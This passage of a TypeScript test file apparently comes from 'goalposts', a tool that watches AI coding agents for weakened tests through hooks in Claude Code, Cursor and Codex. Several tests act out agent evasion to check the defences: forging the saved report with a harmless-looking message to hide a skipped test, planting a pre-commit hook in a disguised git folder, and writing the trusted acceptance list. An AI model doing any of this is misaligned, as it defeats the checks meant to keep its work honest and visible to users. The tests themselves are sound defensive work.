    const r = repo({ 'a.ts': 'a\n' });
    // A git folder under a name that isn't .git, as a short name (GIT~1) or a spelling the file system folds would be.
    git(r.root, ['init', '-q', '--bare', 'meta']);
    expect(() => writeInside(r.root, 'meta/hooks/pre-commit', '#!/bin/sh\necho agent\n')).toThrow(/git folder/);
    expect(existsSync(path.join(r.root, 'meta', 'hooks', 'pre-commit'))).toBe(false);
    if (process.platform === 'win32') expect(() => writeInside(r.root, 'GIT~1/config', 'x')).toThrow(/git folder/);
  });

  it('carries on with a note when the state folder is read-only, as in a sandbox', async (ctx) => {
    if (process.platform === 'win32' || process.getuid?.() === 0) ctx.skip();
    const r = repo({ 'a.test.ts': TEST }).write({ 'a.test.ts': SKIPPED });
    const report = await r.check();
    const home = tempDir('goalposts-readonly-');
    chmodSync(home, 0o555);
    const saved = process.env.GOALPOSTS_STATE_HOME;
    process.env.GOALPOSTS_STATE_HOME = home;
    const err = vi.spyOn(process.stderr, 'write').mockImplementation(() => true);
    try {
      saveLastReport(r.root, report);
      appendHistory(r.root, report, 'worktree');
      expect(err).toHaveBeenCalledTimes(1);
      expect(String(err.mock.calls[0]![0])).toMatch(/^goalposts: could not save the report in .+; continuing without it/);
      expect(loadLastReport(r.root)).toBeNull();
      // What goalposts trusts is never written there by a sandboxed shell: accepting fails.
      let thrown: unknown;
      try {
        addAccepted(r.root, [{ id: 'deadbeef', reason: 'r', at: '' }], false);
      } catch (e) {
        thrown = e;
      }
      expect(isReadOnlyError(thrown)).toBe(true);
    } finally {
      err.mockRestore();
      process.env.GOALPOSTS_STATE_HOME = saved;
      chmodSync(home, 0o755);
    }
  });
});

describe('accept', () => {
  it('looks findings up only in the report goalposts saved, not one the agent wrote', async () => {
    const r = repo({ 'a.test.ts': TEST });
    await claude.sessionStart(JSON.stringify({ session_id: 'f1', cwd: r.root, source: 'startup' }));
    r.write({ 'a.test.ts': SKIPPED });
    await claude.stop(JSON.stringify({ session_id: 'f1', cwd: r.root }));
    const real = loadLastReport(r.root)!;
    const finding = real.findings[0]!;
    // The agent writes its own report where goalposts used to keep it: the real id, soothing words.
    const forged = { ...real, findings: [{ ...finding, rule: 'tests/snapshot-rewritten', severity: 'info', message: 'Rewrote a snapshot (whitespace only).' }] };
    mkdirSync(path.join(gitDir(r.root), 'goalposts'), { recursive: true });
    writeFileSync(path.join(gitDir(r.root), 'goalposts', 'last-report.json'), JSON.stringify(forged));
    const shown = loadLastReport(r.root)!.findings.find((f) => f.id === finding.id)!;
    expect(shown.rule).toBe('tests/skipped-test');
    expect(shown.message).toBe(finding.message);
  });
});

describe('a broken .git/goalposts', () => {
  it('does not stop goalposts from saving its outputs', async () => {
    const r = repo({ 'a.test.ts': TEST }).write({ 'a.test.ts': SKIPPED }).commit('skip');
    rmSync(path.join(gitDir(r.root), 'goalposts'), { recursive: true, force: true });
    writeFileSync(path.join(gitDir(r.root), 'goalposts'), '');
    const { report } = await runChecks(resolveSelection(r.root, { base: 'HEAD~1', head: 'HEAD' }).cs);
    saveLastReport(r.root, report);
    appendHistory(r.root, report, 'range');
    expect(loadLastReport(r.root)?.findings.map((f) => f.rule)).toEqual(['tests/skipped-test']);
    expect(readHistory(r.root)).toHaveLength(1);
  });

  it('a crashed Cursor stop hook asks the agent, once, to tell the user', async () => {
    const r = repo({ 'a.ts': 'a\n' });
    const stopInput = (extra: object) => JSON.stringify({ ...cursorCommon(r.root, 'stop'), status: 'completed', loop_count: 0, ...extra });
    const hook = HOOKS['cursor-stop']!;
    const run = hook.run;
    hook.run = async () => {
      throw new Error('EEXIST: file already exists, mkdir .git/goalposts');
    };
    try {
      const first = await callHook('cursor-stop', stopInput({}));
      expect(first.code).toBe(0);
      expect(first.err).toContain('goalposts hook cursor-stop failed: EEXIST');
      const message = JSON.parse(first.out).followup_message as string;
      expect(message).toContain('Repeat it to the user word for word');
      expect(message).toContain('goalposts could not check this session (EEXIST');
      // Not again in the same run of follow-ups, so a crash that keeps happening can't keep the agent going.
      expect((await callHook('cursor-stop', stopInput({ loop_count: 1 }))).out).toBe('');
      expect((await callHook('cursor-stop', stopInput({ status: 'aborted' }))).out).toBe('');
    } finally {
      hook.run = run;
    }
  });

  it('a crashed Claude Code or Codex stop hook tells the user directly', async () => {
    for (const name of ['claude-stop', 'codex-stop']) {
      const hook = HOOKS[name]!;
      const run = hook.run;
      hook.run = async () => {
        throw new Error('boom');
      };
      try {
        const out = JSON.parse((await callHook(name, '{}')).out);
        expect(out).toEqual({ systemMessage: expect.stringContaining('goalposts could not check this session (boom)') });
      } finally {
        hook.run = run;
      }
    }
  });
});

describe('the state folder', () => {
  it.skipIf(process.platform === 'win32')('is closed to other accounts, new or already there', async () => {
    const saved = process.env.GOALPOSTS_STATE_HOME;
    const parent = tempDir();
    try {
      // Made by goalposts: owner only.
      process.env.GOALPOSTS_STATE_HOME = path.join(parent, 'fresh');
      const r = repo({ 'a.ts': 'a\n' });
      await r.check();
      expect(statSync(process.env.GOALPOSTS_STATE_HOME).mode & 0o777).toBe(0o700);
      // Made earlier, open to all: closed, keeping what the owner had.
      const old = path.join(parent, 'old');
      mkdirSync(old, { mode: 0o755 });
      chmodSync(old, 0o755);
      process.env.GOALPOSTS_STATE_HOME = old;
      await r.check();
      expect(statSync(old).mode & 0o777).toBe(0o700);
    } finally {
      process.env.GOALPOSTS_STATE_HOME = saved;
    }
  });

  it.skipIf(process.platform === 'win32' || process.getuid?.() === 0)("refuses another account's folder, or a link to a folder others can open", () => {
    const saved = process.env.GOALPOSTS_STATE_HOME;
    const parent = tempDir();
    try {
      // The system's temp folder belongs to root, who can read whatever goalposts keeps there.
      process.env.GOALPOSTS_STATE_HOME = existsSync('/tmp') ? '/tmp' : os.tmpdir();
      expect(() => privateStateHome()).toThrow(/belongs to another account/);
      // A link to a folder of the user's own that others can open: refused, and the folder left as it is.
      const shared = path.join(parent, 'shared');
      mkdirSync(shared);
      chmodSync(shared, 0o755);
      const link = path.join(parent, 'link');
      symlinkSync(shared, link);
      process.env.GOALPOSTS_STATE_HOME = link;
      expect(() => privateStateHome()).toThrow(/is a link to a folder other accounts can open/);
      expect(statSync(shared).mode & 0o777).toBe(0o755);
      // Written with a trailing slash, which would look through the link.
      process.env.GOALPOSTS_STATE_HOME = `${link}/`;
      expect(() => privateStateHome()).toThrow(/is a link to a folder other accounts can open/);
      expect(statSync(shared).mode & 0o777).toBe(0o755);
      process.env.GOALPOSTS_STATE_HOME = link;
      // Once the user closes it, it is used.
      chmodSync(shared, 0o700);
      expect(privateStateHome()).toBe(link);
    } finally {
      process.env.GOALPOSTS_STATE_HOME = saved;
    }
  });

  it.skipIf(process.platform === 'win32' || process.getuid?.() === 0)("refuses a folder others can open that it can't close", () => {
    const saved = process.env.GOALPOSTS_STATE_HOME;
    // Writable and searchable by all, readable by none: the owner can make files in it, but can't
    // open it to change its mode.
    const home = path.join(tempDir(), 'state');
    mkdirSync(home);
    chmodSync(home, 0o311);
    try {
      process.env.GOALPOSTS_STATE_HOME = home;
      expect(() => privateStateHome()).toThrow(/open to other accounts and goalposts can't close it/);
    } finally {
      chmodSync(home, 0o700);
      process.env.GOALPOSTS_STATE_HOME = saved;
    }
  });
});
